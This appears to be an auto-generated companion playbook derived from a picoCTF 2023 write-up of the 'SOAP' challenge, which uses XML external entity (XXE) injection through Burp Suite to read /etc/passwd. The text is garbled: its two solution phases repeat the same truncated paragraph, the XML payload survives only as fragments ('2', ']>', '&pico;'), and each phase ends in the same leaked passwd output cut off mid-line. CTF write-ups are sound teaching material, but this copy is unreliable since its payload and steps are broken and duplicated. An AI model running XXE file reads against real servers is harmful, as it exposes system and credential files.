# SOAP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-248B4109275DAB0C`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2023/Web_Exploitation/SOAP.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/Web_Exploitation/SOAP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xxe`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/376

## Concept

Challenge link: https://learn.cylabacademy.org/library/376

## Objective

Reproduce the documented solution for SOAP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Solution
- Solution (command 2)

## Tools

burpsuite, python, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/376

**Expected:** Level: Medium
Points: 100
Tags: picoCTF 2023, Web Exploitation, XXE
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: GEOFFREY NJOGU

Description:
The web project was rushed and no security assessment was done. 
Can you read the /etc/passwd file?

Hints:
1. XML external entity Injection

### exploitation: Solution

It's usually good practice to look through the source code of the web site but in this case we already know what we are looking for thanks to the hint. For more background on XXE see the references below. Start BURP Suite and set 'Intercept' to off under the Proxy -> Intercept tab. Then configure your browser to use Burp as its proxy and go to the web site. Clicking on any of the 'Details' buttons sends POST requests with the following payload We will inject code in this payload to read the /etc

Documented artifact:
2

**Expected:** HTTP/1.1 200 OK
Server: Werkzeug/2.2.3 Python/3.8.10
Date: Fri, 28 Jul 2023 11:58:26 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1023
Connection: close

Invalid ID: root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
no

### exploitation: Solution (command 2)

It's usually good practice to look through the source code of the web site but in this case we already know what we are looking for thanks to the hint. For more background on XXE see the references below. Start BURP Suite and set 'Intercept' to off under the Proxy -> Intercept tab. Then configure your browser to use Burp as its proxy and go to the web site. Clicking on any of the 'Details' buttons sends POST requests with the following payload We will inject code in this payload to read the /etc

Documented artifact:

  ]>
  
    
      &pico;

**Expected:** HTTP/1.1 200 OK
Server: Werkzeug/2.2.3 Python/3.8.10
Date: Fri, 28 Jul 2023 11:58:26 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1023
Connection: close

Invalid ID: root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
no

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2023/Web_Exploitation/SOAP.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/Web_Exploitation/SOAP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
